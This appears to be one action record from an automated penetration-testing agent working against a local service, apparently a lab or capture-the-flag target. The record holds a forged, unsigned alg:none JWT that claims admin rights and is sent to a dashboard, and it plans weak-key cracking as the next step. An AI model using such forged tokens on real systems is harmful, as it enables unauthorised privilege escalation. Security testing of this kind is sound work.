# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试alg:none绕过JWT签名验证

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若服务端不验签或接受alg:none则返回不同内容","directly_call_identifier":"jwt_alg_none_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.; session=eyJ1c2VyX2lkIjoxMDAzMn0.asxIlg.9V_U6kCmc2VLuqwr7Uri4AEy-Sc","https":"auto","method":"GET","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32810/dashboard"},"human_readable_thought":"尝试alg:none绕过JWT签名验证","next_movements":[{"id":"jwt_crack_weak_key","op":"doing"}]}
```

